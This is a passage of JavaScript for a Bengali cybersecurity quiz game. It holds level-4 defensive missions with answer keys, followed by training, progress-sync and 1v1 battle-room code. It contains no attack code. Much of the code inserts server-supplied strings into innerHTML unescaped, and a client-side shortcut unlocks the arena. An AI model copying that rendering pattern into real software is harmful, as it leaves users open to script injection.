    debrief: "পাথ ট্রাভার্সালে অ্যাটাকার রুটে পৌঁছে ডাটাবেজ কনফিগ পড়ে সার্ভার হাইজ্যাক করে। স্ট্রিক্ট হোয়াইটলিস্ট একে পুরোপুরি বন্ধ করে।",
    realWorld: "অসংখ্য ওয়ার্ডপ্রেস প্লাগইন এই পাথ ট্রাভার্সাল বাগ থাকার কারণে হাজার হাজার সাইটের .env ফাইল লিক হয়েছে।"
  },

  // LEVEL 4: ADVANCED ADVERSARY OPERATIONS & HARDENING
  {
    id: "l4m1", level: 4, levelName: "LEVEL 4: ADVERSARY OPS", icon: "🔐", title: "র‍্যানসমওয়্যার ৩-২-১ ব্যাকআপ রুল",
    subtitle: "Ransomware Neutralization", xp: 80, difficulty: "EXPERT", category: "Incident Response",
    scenario: "> RANSOMWARE ATTACK: প্রতিষ্ঠানের সেন্ট্রাল ফাইল সার্ভার লকড। সব এক্সটেনশন .locked এ রূপান্তরিত। ১ লাখ ডলার মুক্তিপণ দাবি।",
    question: "র‍্যানসমওয়্যার আক্রমণে ধ্বংস হয়ে যাওয়া প্রতিষ্ঠানকে শূন্য অর্থ দিয়েও দ্রুত পূর্বাবস্থায় ফিরিয়ে আনার সর্বোত্তম সুরক্ষা কোনটি?",
    answers: [
      "হ্যাকারকে অর্ধেক টাকা অফার করা",
      "এয়ার-গ্যাপড অফলাইন ব্যাকআপ এবং ৩-২-১ ব্যাকআপ পলিসি (৩টি কপি, ২টি আলাদা মিডিয়া, ১টি সম্পূর্ণ অফলাইন/অফসাইট)",
      "কম্পিউটার ফরম্যাট করে ভুলে যাওয়া",
      "সোশ্যাল মিডিয়ায় পোস্ট দেওয়া"
    ],
    correct: 1,
    hint: "হ্যাকার ইন্টারনেটে যা এক্সেস করতে পারে তা এনক্রিপ্ট করতে পারে। কিন্তু অফলাইন ড্রাইভ স্পর্শ করতে পারে না।",
    debrief: "র‍্যানসমওয়্যার কানেক্টেড ক্লাউড ব্যাকআপও এনক্রিপ্ট করে। কেবল ফিজিক্যালি ডিসকানেক্টেড 'অফলাইন ব্যাকআপ'ই ব্যবসা বাঁচিয়ে রাখতে পারে।",
    realWorld: "২০২১ সালে কলোনিয়াল পাইপলাইনে র‍্যানসমওয়্যার হামলায় যুক্তরাষ্ট্রের পুরো পূর্বাঞ্চলে তেল সরবরাহ ব্যাহত হয়েছিল।"
  },
  {
    id: "l4m2", level: 4, levelName: "LEVEL 4: ADVERSARY OPS", icon: "⚡", title: "জিরো-ডে এক্সপ্লয়েট ও বিহেভিয়ারাল এআই",
    subtitle: "Zero-Day Mitigation", xp: 85, difficulty: "EXPERT", category: "Advanced Threats",
    scenario: "> UNPUBLISHED VULN: একটি সফটওয়্যার ত্রুটি যা সিকিউরিটি ভেন্ডর বা পাবলিক কেউ জানে না। কিন্তু অ্যাটাকার গোপনে এটি ব্যবহার করছে।",
    question: "জিরো-ডে এক্সপ্লয়েটের বিরুদ্ধে ট্র্যাডিশনাল সিগনেচার-ভিত্তিক অ্যান্টিভাইরাস কেন ব্যর্থ হয়?",
    answers: [
      "অ্যান্টিভাইরাস উইন্ডোজ আপডেট করে",
      "সিগনেচার ডাটাবেজে এখনো এর কোনো প্যাটার্ন নেই; ফলে একে ধরতে বিহেভিয়ারাল এআই ও জিরো-ট্রাস্ট মাইক্রো-সেগমেন্টেশন প্রয়োজন",
      "জিরো-ডে কেবল ম্যাক কম্পিউটারে কাজ করে",
      "জিরো-ডে ভাইরাস দেখতে ছোট হয়"
    ],
    correct: 1,
    hint: "সিগনেচার কাজ করে চেনা ভাইরাসে। অচেনা ভাইরাসে কেবল তার সন্দেহজনক আচরণ (Behavior) দেখে ধরতে হয়।",
    debrief: "জিরো-ডে সুরক্ষায় বিহেভিয়ারাল অ্যানালাইসিস (EDR/XDR) এবং লিস্ট প্রিভিলেজ আর্কিটেকচার প্রয়োগ করতে হয়, যাতে ভাইরাসের আক্রমণ ছড়িয়ে না পড়ে।",
    realWorld: "স্টাক্সনেট (Stuxnet) ওয়ার্ম একসঙ্গে ৪টি উইন্ডোজ জিরো-ডে ব্যবহার করে পারমাণবিক প্ল্যান্টের সেন্ট্রিফিউজ ধ্বংস করেছিল।"
  },
  {
    id: "l4m3", level: 4, levelName: "LEVEL 4: ADVERSARY OPS", icon: "👁️", title: "ইনফো-স্টিলার ও সেশন হাইজ্যাকিং",
    subtitle: "Redline/Racoon Defense", xp: 85, difficulty: "EXPERT", category: "Malware",
    scenario: "> CRACKED SOFTWARE: একজন কর্মী 'Photoshop Crack' ইনস্টল করল। ব্যাকগ্রাউন্ডে Redline Stealer সচল হয়েছে।",
    question: "ইনফো-স্টিলার ম্যালওয়্যার ব্রাউজার থেকে নিমেষেই কোন গোপন সম্পদ চুরি করে সি২ সার্ভারে পাঠিয়ে দেয়?",
    answers: [
      "শুধুমাত্র ওয়ালপেপার ছবি",
      "ব্রাউজারে সেভ থাকা পাসওয়ার্ড, সেশন কুকিজ, ক্রিপ্টো ওয়ালেট প্রাইভেট কী এবং অটো-ফিল ডাটা",
      "কম্পিউটারের মনিটর রেজোলিউশন",
      "মাউসের ক্লিক সাউন্ড"
    ],
    correct: 1,
    hint: "সেশন কুকি চুরি হলে হ্যাকার পাসওয়ার্ড ও 2FA ছাড়াই সরাসরি লগইন অবস্থায় অ্যাকাউন্টে ঢুকে পড়ে।",
    debrief: "ইনফো-স্টিলার ব্রাউজারের SQLite ডাটাবেজ ডিক্রিপ্ট করে সেশন কুকিজ লিক করে। এই কুকিজ ব্যবহার করে সেশন হাইজ্যাক করে পাসওয়ার্ড বাইপাস করা হয়।",
    realWorld: "ডার্ক ওয়েবে হাজার হাজার বাংলাদেশি ফেসবুক ও লিঙ্কডইন অ্যাকাউন্টের স্টিলার লগ বিক্রি হয় মাত্র কয়েক ডলারে।"
  },
  {
    id: "l4m4", level: 4, levelName: "LEVEL 4: ADVERSARY OPS", icon: "💥", title: "লেয়ার ৭ ডিডিওএস ও ট্র্যাফিক স্ক্রাবিং",
    subtitle: "DDoS Mitigation Architecture", xp: 90, difficulty: "EXPERT", category: "Network Defense",
    scenario: "> 100,000 IOT BOTNET: ই-কমার্স সাইটের দিকে সেকেন্ডে ৪০ লাখ এইচটিটিপি রিকোয়েস্ট ধেয়ে আসছে। সাইট ডাউন হওয়ার উপক্রম।",
    question: "এই লেয়ার ৭ ডিডিওএস আক্রমণ সফলভাবে প্রতিহত করতে কোনটি সবচেয়ে কার্যকর প্রযুক্তি?",
    answers: [
      "হোস্টিং প্রোভাইডারকে ফোন করা",
      "এনি-কাস্ট সিডিএন (Cloudflare/Akamai) ডিস্ট্রিবিউশন, গ্লোবাল ট্র্যাফিক স্ক্রাবিং, রেট-লিমিটিং এবং ক্লাউড ওয়াফ চ্যালেঞ্জ",
      "সার্ভার শাটডাউন করে রাখা",
      "সব ইউজারের অ্যাকাউন্ট ডিলিট করা"
    ],
    correct: 1,
    hint: "গ্লোবাল এজ নেটওয়ার্ক আক্রমণটিকে বিশ্বের শত শত ডেটাসেন্টারে ভাগ করে স্ক্রাব করে ফেলে।",
    debrief: "Cloudflare/AWS Shield এর মতো স্ক্রাবিং সেন্টার বট ট্র্যাফিককে চ্যালেঞ্জ করে (JS/Captcha) ফিল্টার করে এবং আসল ভ্যালিড ইউজারকে অরিজিন সার্ভারে পৌঁছাতে দেয়।",
    realWorld: "২০২৩ সালে রেকর্ড ৩.৮ টেরাবিট পার সেকেন্ড গতির ডিডিওএস আক্রমণ ক্লাউডফ্লেয়ার স্বয়ংক্রিয়ভাবে মিটিগেট করেছিল।"
  },
  {
    id: "l4m5", level: 4, levelName: "LEVEL 4: ADVERSARY OPS", icon: "👑", title: "জিরো ট্রাস্ট আর্কিটেকচার (NIST 800-207)",
    subtitle: "Enterprise Defense Master", xp: 100, difficulty: "EXPERT", category: "Enterprise Defense",
    scenario: "> ENTERPRISE ARCHITECTURE: আপনি একটি ন্যাশনাল ফিনটেক ইনফ্রাস্ট্রাকচার ডিজাইন করছেন।",
    question: "জিরো ট্রাস্ট (Zero Trust) মডেলের মূল দর্শন কোনটি?",
    answers: [
      "অফিসের ভেতরের সব কম্পিউটার ও এমপ্লয়িকে বিশ্বাস করা",
      "'Never Trust, Always Verify' — নেটওয়ার্কের ভেতরের বা বাইরের কোনো এন্টিটিকেই বিশ্বাস না করে প্রতিটি রিকোয়েস্টে কঠোর আইডেন্টিটি, ডিভাইস ও এক্সেস ভ্যালিডেশন নিশ্চিত করা",
      "কোনো সফটওয়্যার আপডেট না করা",
      "সবাইকে অ্যাডমিন পাসওয়ার্ড দেওয়া"
    ],
    correct: 1,
    hint: "পুরনো পেরিমিটার ক্যাসল মডেল বাতিল করে প্রতিটি মাইক্রো-সার্ভিস ও রিকোয়েস্ট লেভেলে প্রমাণ বাধ্যতামূলক করা।",
    debrief: "জিরো ট্রাস্টে ধরে নেওয়া হয় হ্যাকার ইতিমধ্যে নেটওয়ার্কে অবস্থান করছে (Assume Breach)। তাই মাইক্রো-সেগমেন্টেশন ও লিস্ট-প্রিভিলেজ ছাড়া কোনো সার্ভিস এক্সেস করা যায় না।",
    realWorld: "SentinelX Defense প্ল্যাটফর্ম ঠিক এই জিরো-ট্রাস্ট ও জিরো-ব্রিচ ফিলোসফির ওপর প্রতিষ্ঠিত।"
  }
];

// ============ GLOBAL GAME APP STATE ============

// ============ GLOBAL GAME APP STATE ============
let state = {
  account: {
    username: localStorage.getItem('cyber_user') || 'Guest_Operative',
    gender: localStorage.getItem('cyber_gender') || 'male',
    avatar: localStorage.getItem('cyber_avatar') || '👨‍💻',
    division: localStorage.getItem('cyber_division') || 'Dhaka',
    level4Completed: localStorage.getItem('cyber_l4_done') === 'true',
    completedMissions: JSON.parse(localStorage.getItem('cyber_missions') || '[]'),
    xp: parseInt(localStorage.getItem('cyber_xp')) || 0,
    trophies: parseInt(localStorage.getItem('cyber_trophies')) || 100,
    rank: 'Script Kiddie',
    badges: JSON.parse(localStorage.getItem('cyber_badges') || '["recruit_2026"]'),
    lastDailyChallengeDate: localStorage.getItem('cyber_daily_date') || null,
    battles: { total: 0, wins: 0, losses: 0, winStreak: 0 }
  },
  activeTab: 'training',
  currentTrainingMission: null,
  hintUsed: false,
  answered: false,
  authTab: 'register', // 'register' or 'login'
  authSelectedGender: 'male',
  authUploadedPhoto: null,
  // 1v1 Battle State
  battle: {
    activeRoom: null,
    pollTimer: null,
    roundTimer: null,
    timeLeft: 12
  },
  leaderboardType: 'trophies', // 'trophies' or 'xp'
  comms: {
    activeChannel: 'global',
    directRecipient: null,
    pollTimer: null
  },
  recoveryMethod: 'key'
};

// ============ APP INITIALIZATION ============
document.addEventListener('DOMContentLoaded', () => {
  initMatrixCanvas();
  initAvatarPickers();
  setupPwaPrompt();
  syncLocalProfileHUD();
  checkAndFetchServerProfile();
  renderTrainingPathway();
  initDailyThreatChallenge();
  checkCombatGate();

  // If user is currently guest/unregistered, open friendly Welcome/Auth modal after brief pause
  if (!localStorage.getItem('cyber_user') || localStorage.getItem('cyber_user') === 'Guest_Operative') {
    setTimeout(() => {
      openAuthModal();
    }, 600);
  }

  // Handle URL query parameters (?room=... or ?cert=...)
  const urlParams = new URLSearchParams(window.location.search);
  const qRoom = urlParams.get('room');
  if (qRoom) {
    switchMainTab('battle');
    document.getElementById('joinRoomCodeInput').value = qRoom;
    setTimeout(() => joinPrivateRoom(), 500);
  }
  const qCert = urlParams.get('cert');
  if (qCert) {
    setTimeout(() => verifyCertificateByCode(qCert), 400);
  }
});

// ============ TAB NAVIGATION ============
function switchMainTab(tab) {
  sounds.click();
  state.activeTab = tab;

  // Buttons
  document.getElementById('tabTrainingBtn').className = tab === 'training' ? 'px-4 py-2 rounded-xl bg-cyan-500 text-slate-950 font-bold transition-all flex items-center gap-2' : 'px-4 py-2 rounded-xl text-slate-400 hover:text-white hover:bg-slate-900 transition-all flex items-center gap-2';
  document.getElementById('tabBattleBtn').className = tab === 'battle' ? 'px-4 py-2 rounded-xl bg-cyan-500 text-slate-950 font-bold transition-all flex items-center gap-2 relative' : 'px-4 py-2 rounded-xl text-slate-400 hover:text-white hover:bg-slate-900 transition-all flex items-center gap-2 relative';
  document.getElementById('tabProfileBtn').className = tab === 'profile' ? 'px-3.5 py-2 rounded-xl bg-cyan-500 text-slate-950 font-bold transition-all flex items-center gap-1.5' : 'px-3.5 py-2 rounded-xl text-slate-400 hover:text-white hover:bg-slate-900 transition-all flex items-center gap-1.5';
  document.getElementById('tabLeaderboardBtn').className = tab === 'leaderboard' ? 'px-3.5 py-2 rounded-xl bg-cyan-500 text-slate-950 font-bold transition-all flex items-center gap-1.5' : 'px-3.5 py-2 rounded-xl text-slate-400 hover:text-white hover:bg-slate-900 transition-all flex items-center gap-1.5';
  
  const commsBtn = document.getElementById('tabCommsBtn');
  if (commsBtn) {
    commsBtn.className = tab === 'comms' ? 'px-3.5 py-2 rounded-xl bg-cyan-500 text-slate-950 font-bold transition-all flex items-center gap-1.5 relative' : 'px-3.5 py-2 rounded-xl text-slate-400 hover:text-white hover:bg-slate-900 transition-all flex items-center gap-1.5 relative';
  }

  const termBtn = document.getElementById('tabTerminalBtn');
  if (termBtn) {
    termBtn.className = tab === 'terminal' ? 'px-3.5 py-2 rounded-xl bg-cyan-500 text-slate-950 font-bold transition-all flex items-center gap-1.5' : 'px-3.5 py-2 rounded-xl text-slate-400 hover:text-white hover:bg-slate-900 transition-all flex items-center gap-1.5';
  }

  const labsBtn = document.getElementById('tabLabsBtn');
  if (labsBtn) {
    labsBtn.className = tab === 'labs' ? 'px-3.5 py-2 rounded-xl bg-cyan-500 text-slate-950 font-bold transition-all flex items-center gap-1.5' : 'px-3.5 py-2 rounded-xl text-slate-400 hover:text-white hover:bg-slate-900 transition-all flex items-center gap-1.5';
  }

  // Views
  document.getElementById('viewTraining').classList.toggle('hidden', tab !== 'training');
  document.getElementById('viewBattle').classList.toggle('hidden', tab !== 'battle');
  document.getElementById('viewProfile').classList.toggle('hidden', tab !== 'profile');
  document.getElementById('viewLeaderboard').classList.toggle('hidden', tab !== 'leaderboard');
  const viewComms = document.getElementById('viewComms');
  if (viewComms) viewComms.classList.toggle('hidden', tab !== 'comms');
  const viewTerminal = document.getElementById('viewTerminal');
  if (viewTerminal) viewTerminal.classList.toggle('hidden', tab !== 'terminal');
  const viewLabs = document.getElementById('viewLabs');
  if (viewLabs) viewLabs.classList.toggle('hidden', tab !== 'labs');

  if (tab === 'comms') initCommsHub();
  else stopCommsPolling();

  if (tab === 'terminal') initTerminal();
  if (tab === 'labs') initLabsView();
  if (tab === 'battle') checkCombatGate();
  if (tab === 'profile') renderProfileStats();
  if (tab === 'leaderboard') fetchTrophyLeaderboard();
}

function openProfileTab() {
  switchMainTab('profile');
}

// ============ CHECK COMBAT LICENSE GATE (LEVEL 4 UNLOCK) ============
function checkCombatGate() {
  const isUnlocked = state.account.level4Completed || state.account.completedMissions.length >= 15;
  state.account.level4Completed = isUnlocked;

  const lockBadge = document.getElementById('combatLockBadge');
  const lockedScreen = document.getElementById('battleGateLocked');
  const lobbyScreen = document.getElementById('battleArenaLobby');
  const progressText = document.getElementById('trainingProgressText');
  const progressBar = document.getElementById('trainingProgressBar');
  const licenseLabel = document.getElementById('licenseStatusLabel');

  const solved = state.account.completedMissions.length;
  const pct = Math.min(100, Math.round((solved / 20) * 100));

  if (progressText) progressText.textContent = `${solved} / 20 Solved`;
  if (progressBar) progressBar.style.width = `${pct}%`;

  if (isUnlocked) {
    if (lockBadge) {
      lockBadge.textContent = 'UNLOCKED';
      lockBadge.className = 'text-[8px] font-orbitron bg-emerald-500/20 text-emerald-400 border border-emerald-500/30 px-1 rounded ml-1';
    }
    if (lockedScreen) lockedScreen.classList.add('hidden');
    if (lobbyScreen) lobbyScreen.classList.remove('hidden');
    if (licenseLabel) {
      licenseLabel.textContent = '✓ COMBAT LICENSE ACTIVE — 1v1 DUEL UNLOCKED';
      licenseLabel.className = 'text-[10px] text-emerald-400 mt-1.5 text-center font-bold';
    }
  } else {
    if (lockBadge) {
      lockBadge.textContent = 'LOCKED';
      lockBadge.className = 'text-[8px] font-orbitron bg-red-500/20 text-red-400 border border-red-500/30 px-1 rounded ml-1';
    }
    if (lockedScreen) lockedScreen.classList.remove('hidden');
    if (lobbyScreen) lobbyScreen.classList.add('hidden');
    document.getElementById('lockedGateProgress').textContent = `${solved} / 20 Missions`;
    document.getElementById('lockedGateBar').style.width = `${pct}%`;
  }
}

// Instant Dev/Test Shortcut to test Level 5 Live 1v1 Arena immediately
function instantUnlockCombatLicense() {
  sounds.correct();
  haptic('win');
  triggerConfetti();
  state.account.level4Completed = true;
  saveLocalAccount();
  syncLocalProfileHUD();
  checkCombatGate();
  alert('⚡ FAST TEST ACCESS GRANTED! Level 5 Live 1v1 Battle Arena is now UNLOCKED!');
}

// ============ TRAINING ACADEMY PATHWAY RENDERING ============
function renderTrainingPathway() {
  const container = document.getElementById('trainingRoadmap');
  container.innerHTML = '';

  let currentSet = false;

  TRAINING_MISSIONS.forEach((m, idx) => {
    const isCompleted = state.account.completedMissions.includes(m.id);
    const isUnlocked = idx === 0 || state.account.completedMissions.includes(TRAINING_MISSIONS[idx - 1].id);
    const isCurrent = isUnlocked && !isCompleted && !currentSet;
    if (isCurrent) currentSet = true;

    // Zigzag alternating layout
    const offsetClass = idx % 3 === 0 ? 'translate-x-0' : idx % 3 === 1 ? 'translate-x-8 sm:translate-x-16' : '-translate-x-8 sm:-translate-x-16';

    const nodeDiv = document.createElement('div');
    nodeDiv.className = `flex flex-col items-center transition-all ${offsetClass}`;

    let nodeBtn = '';
    if (isCompleted) {
      nodeBtn = `
        <div onclick="openTrainingMission('${m.id}')" class="journey-node cursor-pointer w-16 h-16 sm:w-20 sm:h-20 rounded-full bg-emerald-500/20 border-2 border-emerald-400 flex flex-col items-center justify-center shadow-lg hover:scale-105">
          <span class="text-xl sm:text-2xl">${m.icon}</span>
          <span class="text-[9px] font-mono-cyber font-bold text-emerald-300">✓ PASS</span>
        </div>
      `;
    } else if (isCurrent) {
      nodeBtn = `
        <div onclick="openTrainingMission('${m.id}')" class="journey-node cursor-pointer w-20 h-20 sm:w-24 sm:h-24 rounded-full bg-cyan-500/25 border-3 border-cyan-400 flex flex-col items-center justify-center shadow-2xl hover:scale-110 relative">
          <span class="text-2xl sm:text-3xl">${m.icon}</span>
          <span class="text-[10px] font-mono-cyber font-black text-cyan-300 animate-pulse">TRAIN</span>
          <span class="absolute -top-1 -right-1 w-3 h-3 rounded-full bg-cyan-400 animate-ping"></span>
        </div>
      `;
    } else {
      nodeBtn = `
        <div class="journey-node w-14 h-14 sm:w-16 sm:h-16 rounded-full bg-slate-900 border border-slate-800 flex flex-col items-center justify-center opacity-40 cursor-not-allowed">
          <span class="text-base sm:text-lg">🔒</span>
        </div>
      `;
    }

    nodeDiv.innerHTML = `
      ${nodeBtn}
      <div class="mt-2 text-center max-w-[170px]">
        <div class="text-[11px] font-orbitron font-bold text-white truncate ${isCurrent ? 'text-cyan-400' : ''}">${m.title}</div>
        <div class="text-[9px] font-mono-cyber text-slate-500">${m.levelName} • +${m.xp} XP</div>
      </div>
    `;

    container.appendChild(nodeDiv);
  });
}

function openTrainingMission(missionId) {
  sounds.click();
  haptic('light');

  const mission = TRAINING_MISSIONS.find(m => m.id === missionId);
  if (!mission) return;

  state.currentTrainingMission = mission;
  state.hintUsed = false;
  state.answered = false;

  document.getElementById('tModalBadge').textContent = mission.levelName;
  document.getElementById('tModalCategory').textContent = mission.category.toUpperCase();
  document.getElementById('tModalXP').textContent = `+${mission.xp} XP`;
  document.getElementById('tModalTitle').textContent = `${mission.icon} ${mission.title}`;
  document.getElementById('tModalSubtitle').textContent = mission.subtitle;
  document.getElementById('tModalScenario').innerHTML = mission.scenario.replace(/\n/g, '<br>');
  document.getElementById('tModalQuestion').textContent = mission.question;

  const choicesContainer = document.getElementById('tModalChoices');
  choicesContainer.innerHTML = mission.answers.map((ans, idx) => `
    <button onclick="submitTrainingAnswer(${idx})" class="battle-choice w-full text-left p-3.5 rounded-xl font-mono-cyber text-xs text-slate-300 flex items-start gap-3">
      <span class="font-bold text-cyan-400">${String.fromCharCode(65 + idx)}.</span>
      <span class="flex-1">${ans}</span>
    </button>
  `).join('');

  document.getElementById('tModalDebrief').classList.add('hidden');
  document.getElementById('tModalNextBtn').classList.add('hidden');
  document.getElementById('tModalHintBtn').disabled = false;
  document.getElementById('tModalHintBtn').classList.remove('opacity-40');

  document.getElementById('trainingModal').classList.remove('hidden');
}

function closeTrainingModal() {
  sounds.click();
  document.getElementById('trainingModal').classList.add('hidden');
}

function submitTrainingAnswer(choiceIdx) {
  if (state.answered) return;
  state.answered = true;

  const mission = state.currentTrainingMission;
  const isCorrect = choiceIdx === mission.correct;
  const buttons = document.querySelectorAll('#tModalChoices button');

  if (isCorrect) {
    sounds.correct();
    haptic('win');
    buttons[choiceIdx].classList.add('bg-emerald-500/20', 'border-emerald-500', 'text-emerald-300');

    const xpEarned = Math.max(5, mission.xp - (state.hintUsed ? 5 : 0));
    state.account.xp += xpEarned;

    if (!state.account.completedMissions.includes(mission.id)) {
      state.account.completedMissions.push(mission.id);
    }

    saveLocalAccount();
    syncLocalProfileHUD();
    syncTrainingProgressToServer(mission.id, xpEarned);

    // Check if Level 4 just completed (15+ missions)
    if (state.account.completedMissions.length === 15) {
      state.account.level4Completed = true;
      triggerConfetti();
      alert('🎉 CONGRATULATIONS OPERATIVE! Level 4 Training Mastered!\n\nYou have officially earned your COMBAT LICENSE. Level 5 Live 1v1 Battle Arena is now UNLOCKED!');
    }
  } else {
    sounds.wrong();
    haptic('hit');
    buttons[choiceIdx].classList.add('bg-rose-500/20', 'border-rose-500', 'text-rose-300');
    buttons[mission.correct].classList.add('bg-emerald-500/20', 'border-emerald-500', 'text-emerald-300');
  }

  // Show debrief
  document.getElementById('tModalDebriefText').textContent = mission.debrief;
  document.getElementById('tModalRealWorld').innerHTML = `<strong>🌐 REAL-WORLD PRECEDENT:</strong> ${mission.realWorld}`;
  document.getElementById('tModalDebrief').classList.remove('hidden');
  document.getElementById('tModalNextBtn').classList.remove('hidden');
  document.getElementById('tModalHintBtn').classList.add('opacity-40');
  document.getElementById('tModalHintBtn').disabled = true;

  renderTrainingPathway();
  checkCombatGate();
}

function useTrainingHint() {
  if (state.answered || state.hintUsed) return;
  state.hintUsed = true;
  sounds.click();
  haptic('light');

  const mission = state.currentTrainingMission;
  alert(`💡 TACTICAL HINT:\n\n${mission.hint}\n\n(-5 XP penalty applies for this mission)`);
  document.getElementById('tModalHintBtn').classList.add('opacity-40');
  document.getElementById('tModalHintBtn').disabled = true;
}

function proceedNextTrainingNode() {
  closeTrainingModal();
  const currentIdx = TRAINING_MISSIONS.findIndex(m => m.id === state.currentTrainingMission.id);
  if (currentIdx < TRAINING_MISSIONS.length - 1) {
    setTimeout(() => openTrainingMission(TRAINING_MISSIONS[currentIdx + 1].id), 250);
  } else {
    triggerConfetti();
    alert('👑 ALL TRAINING NODES MASTERED! Proceed to Level 5 Live 1v1 Battle Arena!');
    switchMainTab('battle');
  }
}

async function syncTrainingProgressToServer(missionId, xpEarned) {
  try {
    const res = await fetch(API_BASE + '/api/cyber/progress/sync', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: state.account.username,
        missionId,
        xpEarned,
        isCompleted: true
      })
    });
    if (res.ok) {
      const data = await res.json();
      if (data.success && data.profile) {
        state.account.level4Completed = data.profile.level4Completed;
        state.account.trophies = data.profile.trophies;
        state.account.rank = data.profile.rank;
        saveLocalAccount();
        syncLocalProfileHUD();
      }
    }
  } catch (e) {}
}

// ============ LEVEL 5 LIVE 1v1 BATTLE ENGINE ============
async function startQuickMatch() {
  sounds.click();
  document.getElementById('battleArenaLobby').classList.add('hidden');
  document.getElementById('battleCombatScreen').classList.remove('hidden');
  document.getElementById('combatLogBox').innerHTML = `<div class="text-cyan-400 font-bold">📡 Matchmaking... Searching active cyber opponents or AI bot...</div>`;
  document.getElementById('combatChatMessages').innerHTML = `<div class="text-slate-500 text-center py-2 text-[11px]">Chat channel active. Send a tactical taunt or message to your opponent!</div>`;

  try {
    const res = await fetch(API_BASE + '/api/cyber/battle/quickmatch', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: state.account.username,
        avatar: state.account.avatar,
        division: state.account.division,
        gender: state.account.gender
      })
    });

    const data = await res.json();
    if (data.success && data.room) {
      initBattleRoom(data.room);
    } else {
      alert(data.error || 'Failed to initialize match.');
      returnToArenaLobby();
    }
  } catch (err) {
    alert('Network error establishing battle connection.');
    returnToArenaLobby();
  }
}

async function createPrivateRoom() {
  sounds.click();
  try {
    const res = await fetch(API_BASE + '/api/cyber/battle/create-room', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        hostUsername: state.account.username,
        hostAvatar: state.account.avatar,
        hostDivision: state.account.division,
        hostGender: state.account.gender
      })
    });

    const data = await res.json();
    if (data.success && data.room) {
      const box = document.getElementById('createdRoomCodeBox');
      box.innerHTML = `
        <div>ROOM CODE: <span class="text-cyan-400">${data.room.id}</span></div>
        <div class="text-[10px] text-slate-400 font-mono-cyber mt-1 font-normal">Waiting for challenger to join...</div>
      `;
      box.classList.remove('hidden');

      // Start waiting & polling
      initBattleRoom(data.room);
    }
  } catch (err) {
    alert('Failed to generate private room code.');
  }
}

async function joinPrivateRoom() {
  sounds.click();
  const code = document.getElementById('joinRoomCodeInput').value.trim().toUpperCase();
  if (!code) return alert('Please enter 6-digit room code.');

  try {
    const res = await fetch(API_BASE + '/api/cyber/battle/join-room', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        roomId: code,
        guestUsername: state.account.username,
        guestAvatar: state.account.avatar,
        guestDivision: state.account.division,
        guestGender: state.account.gender
      })
    });

    const data = await res.json();
    if (data.success && data.room) {
      document.getElementById('battleArenaLobby').classList.add('hidden');
      document.getElementById('battleCombatScreen').classList.remove('hidden');
      initBattleRoom(data.room);
    } else {
      alert(data.error || 'Room not found or expired.');
    }
  } catch (err) {
    alert('Failed to join private room.');
  }
}

function initBattleRoom(room) {
  state.battle.activeRoom = room;

  // Poll room updates every 1 second
  clearInterval(state.battle.pollTimer);
  state.battle.pollTimer = setInterval(() => pollBattleRoomState(room.id), 1000);

  renderBattleUI(room);
  startRoundTimer();
}

async function pollBattleRoomState(roomId) {
  try {
    const res = await fetch(API_BASE + `/api/cyber/battle/poll/${roomId}`);
    if (!res.ok) return;
    const data = await res.json();
    if (data.success && data.room) {
      state.battle.activeRoom = data.room;
      renderBattleUI(data.room);

      // Render live chat messages
      renderBattleChatMessages(data.room.chatMessages || []);

      if (data.room.status === 'FINISHED') {
        clearInterval(state.battle.pollTimer);
        clearInterval(state.battle.roundTimer);
        setTimeout(() => showBattleVictory(data.room), 800);
      }
    }
  } catch (e) {}
}

function renderBattleUI(room) {
  const isHost = room.player1.username.toLowerCase() === state.account.username.toLowerCase();
  const you = isHost ? room.player1 : room.player2;
  const opp = isHost ? room.player2 : room.player1;

  // P1 (YOU)
  if (you) {
    document.getElementById('combatP1Avatar').innerHTML = renderAvatarHTML(you.avatar, "w-full h-full");
    document.getElementById('combatP1Name').textContent = you.username;
    document.getElementById('combatP1Division').textContent = you.division || 'Bangladesh';
    document.getElementById('combatP1HPText').textContent = `${you.hp} HP`;
    document.getElementById('combatP1HPBar').style.width = `${Math.max(0, you.hp)}%`;
    const p1GenderEl = document.getElementById('combatP1Gender');
    if (p1GenderEl) p1GenderEl.innerHTML = you.gender === 'female' ? '♀️ Female' : '♂️ Male';
  }

  // P2 (OPPONENT)
  if (opp) {
    document.getElementById('combatP2Avatar').innerHTML = renderAvatarHTML(opp.avatar, "w-full h-full");
    document.getElementById('combatP2Name').textContent = opp.username;
    document.getElementById('combatP2Division').textContent = opp.division || 'Bangladesh';
    document.getElementById('combatP2HPText').textContent = `${opp.hp} HP`;
    document.getElementById('combatP2HPBar').style.width = `${Math.max(0, opp.hp)}%`;
    const p2GenderEl = document.getElementById('combatP2Gender');
    if (p2GenderEl) p2GenderEl.innerHTML = opp.gender === 'female' ? '♀️ Female' : '♂️ Male';
  } else {
    document.getElementById('combatP2Name').textContent = 'Waiting challenger...';
    document.getElementById('combatP2HPText').textContent = '100 HP';
    document.getElementById('combatP2HPBar').style.width = '100%';
  }

  // Round
  document.getElementById('combatRoundTracker').textContent = `${room.currentRoundIdx + 1} / ${room.rounds.length}`;

  const currentRound = room.rounds[room.currentRoundIdx];
  if (currentRound) {
    document.getElementById('combatScenarioText').textContent = currentRound.scenario;
    document.getElementById('combatQuestionText').textContent = currentRound.question;

    const answered = you && you.answeredRounds[room.currentRoundIdx] !== undefined;
    const choicesGrid = document.getElementById('combatChoicesGrid');

    choicesGrid.innerHTML = currentRound.options.map((opt, idx) => `
      <button onclick="submitCombatMove(${room.currentRoundIdx}, ${idx})" ${answered ? 'disabled' : ''} class="battle-choice p-3 rounded-xl text-left text-xs ${answered ? 'opacity-50 cursor-not-allowed' : 'hover:border-cyan-400'} flex items-start gap-2.5">
        <span class="font-bold text-cyan-400">${String.fromCharCode(65 + idx)}.</span>
        <span class="flex-1 text-slate-200">${opt}</span>
      </button>
    `).join('');
  }

  // Combat Log
  const logBox = document.getElementById('combatLogBox');
  logBox.innerHTML = room.combatLog.map(l => `<div>${l}</div>`).join('');
  logBox.scrollTop = logBox.scrollHeight;
}

// ============ 1v1 LIVE COMBAT CHAT ============
let lastChatMsgCount = 0;
function renderBattleChatMessages(messages) {
  const container = document.getElementById('combatChatMessages');
  if (!container) return;

  if (messages.length === 0) {
